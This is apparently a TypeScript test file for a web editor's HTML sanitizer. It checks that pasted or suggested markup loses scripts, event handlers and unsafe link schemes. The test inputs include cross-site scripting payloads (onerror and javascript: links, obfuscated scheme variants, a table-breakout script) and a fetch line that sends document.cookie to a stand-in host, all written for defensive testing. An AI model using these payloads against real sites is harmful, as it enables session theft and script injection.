import { describe, expect, it } from 'vitest'
import { cleanCore, cleanSuggestion, isSafeUrl, shapeOf } from '../src/html/clean.ts'
import { CORPUS } from './corpus.ts'

describe('cleanCore', () => {
  it('strips media, scripts and event handlers from pasted markup', () => {
    const out = cleanCore(
      'Pasted <img src=x onerror="alert(1)"><script>alert(2)</script><b onclick="x()">safely</b> <a href="javascript:alert(3)">here</a>',
      'text'
    )
    expect(out).toBe('Pasted <b>safely</b> <a>here</a>')
  })

  it('keeps no data-*, aria-*, style, id or contenteditable attribute', () => {
    const out = cleanCore(
      '<b data-fling-editable="" data-x="1" aria-label="l" style="color:red" id="i" contenteditable="true" class="k" title="t">x</b>',
      'text'
    )
    expect(out).toBe('<b class="k" title="t">x</b>')
  })

  it('keeps the attributes a page uses on inline elements', () => {
    const html =
      '<time datetime="2026-12-19T10:00:00Z">today</time> <bdo dir="rtl" lang="ar">x</bdo> <data value="4">four</data>'
    expect(cleanCore(html, 'text')).toBe(html)
  })

  it('lets links go to http, https, mailto and paths on the site, and nowhere else', () => {
    for (const href of [
      'https://example.com/a',
      'http://x.test',
      'mailto:a@example.com',
      '#top',
      '/a',
      './b',
      '../c',
      'd.html?x#y',
    ]) {
      expect(cleanCore(`<a href="${href}">l</a>`, 'text')).toBe(`<a href="${href}">l</a>`)
    }
    for (const href of [
      'javascript:alert(1)',
      'JAVASCRIPT:x',
      'java\tscript:x',
      ' javascript:x',
      'data:text/html,x',
      'vbscript:x',
      'tel:1',
      'file:///etc',
    ]) {
      expect(cleanCore(`<a href="${href}">l</a>`, 'text')).toBe('<a>l</a>')
    }
  })

  it('drops code and embedded documents with their contents, and other blocks around theirs', () => {
    expect(
      cleanCore(
        '<style>b{}</style><svg><g>s</g></svg><template>t</template><iframe>i</iframe>kept',
        'text'
      )
    ).toBe('kept')
    expect(cleanCore('<h2>Title</h2><p>para <b>bold</b></p><div>div</div>', 'text')).toBe(
      'Titlepara <b>bold</b>div'
    )
  })

  it('keeps a list only where a list may go', () => {
    expect(cleanCore('<ul><li>a</li><li>b</li></ul>', 'text')).toBe('ab')
    expect(cleanCore('<li>a</li><li>b <i>c</i></li>', 'list')).toBe('<li>a</li><li>b <i>c</i></li>')
    expect(cleanCore('<ol class="steps"><li>made a list</li></ol>', 'list')).toBe(
      '<ol class="steps"><li>made a list</li></ol>'
    )
  })

  it('cleans a table inside a table, so rows and cells parse', () => {
    expect(cleanCore('<tr><td>a</td><td>b</td></tr>', 'text')).toBe('ab')
    expect(cleanCore('<tr><td>a</td><td>b</td></tr>', 'table')).toBe(
      '<tbody><tr><td>a</td><td>b</td></tr></tbody>'
    )
    expect(
      cleanCore(
        '<thead><tr><th scope="col" class="h" onclick="x()">Q</th></tr></thead><tbody><tr><td colspan="2"><div>d</div></td></tr></tbody>',
        'table'
      )
    ).toBe(
      '<thead><tr><th scope="col" class="h">Q</th></tr></thead><tbody><tr><td colspan="2">d</td></tr></tbody>'
    )
    expect(cleanCore('</table><script>alert(1)</script><b>after</b>', 'table')).toBe('')
  })

  it('spells entities as the browser does', () => {
    expect(cleanCore('a &amp; b&nbsp;c &lt;d&gt; "e"', 'text')).toBe(
      'a &amp; b&nbsp;c &lt;d&gt; "e"'
    )
  })

  it('is stable: cleaning its own output changes nothing', () => {
    for (const [html, shape] of CORPUS) {
      const once = cleanCore(html, shape)
      expect(cleanCore(once, shape), html).toBe(once)
      expect(once, html).not.toMatch(
        /<(script|img|iframe|svg|style|math)|on\w+=|javascript:|data-|aria-|style=/i
      )
    }
  })
})

describe('isSafeUrl', () => {
  it('ignores whitespace and control characters a browser would', () => {
    expect(isSafeUrl(' https://example.com ')).toBe(true)
    expect(isSafeUrl('java\nscript:alert(1)')).toBe(false)
    expect(isSafeUrl('\u0001javascript:alert(1)')).toBe(false)
  })
})

describe('shapeOf and cleanSuggestion', () => {
  it('derive the shape from where the suggestion lands', () => {
    expect(shapeOf({ chain: [['p', 1]], kind: 'inner', table: false })).toBe('text')
    expect(shapeOf({ chain: [['ul', 1]], kind: 'inner', table: false })).toBe('list')
    expect(shapeOf({ chain: [['p', 1]], kind: 'outer', table: false })).toBe('list')
    expect(shapeOf({ chain: [['table', 1]], kind: 'inner', table: true })).toBe('table')
  })

  it('accepts a whole element only as one list', () => {
    const at = { chain: [['p', 1]] as [string, number][], kind: 'outer' as const, table: false }
    expect(cleanSuggestion({ ...at, after: '<ol><li>x</li></ol>' })).toBe('<ol><li>x</li></ol>')
    expect(cleanSuggestion({ ...at, after: '<p>x</p>' })).toBeNull()
    expect(cleanSuggestion({ ...at, after: '<ol><li>x</li></ol><ul><li>y</li></ul>' })).toBeNull()
    expect(cleanSuggestion({ ...at, after: 'text<ol><li>x</li></ol>' })).toBeNull()
    expect(cleanSuggestion({ ...at, after: '<ol onclick="x()"><li>x</li></ol>' })).toBe(
      '<ol><li>x</li></ol>'
    )
  })

  it('refuses a block the editor never offers, whatever its contents', () => {
    for (const chain of [
      [['script', 1]],
      [['style', 1]],
      [
        ['svg', 1],
        ['style', 1],
      ],
      [
        ['template', 1],
        ['p', 1],
      ],
    ]) {
      expect(
        cleanSuggestion({
          chain: chain as [string, number][],
          kind: 'inner',
          table: false,
          after: "fetch('//x/?'+document.cookie)",
        })
      ).toBeNull()
    }
  })

  it('cleans contents by their shape', () => {
    expect(
      cleanSuggestion({
        chain: [['p', 1]],
        kind: 'inner',
        table: false,
        after: '<ul><li>x</li></ul>',
      })
    ).toBe('x')
    expect(
      cleanSuggestion({
        chain: [['table', 1]],
        kind: 'inner',
        table: true,
        after: '<tr><td>x</td></tr>',
      })
    ).toBe('<tbody><tr><td>x</td></tr></tbody>')
  })
})
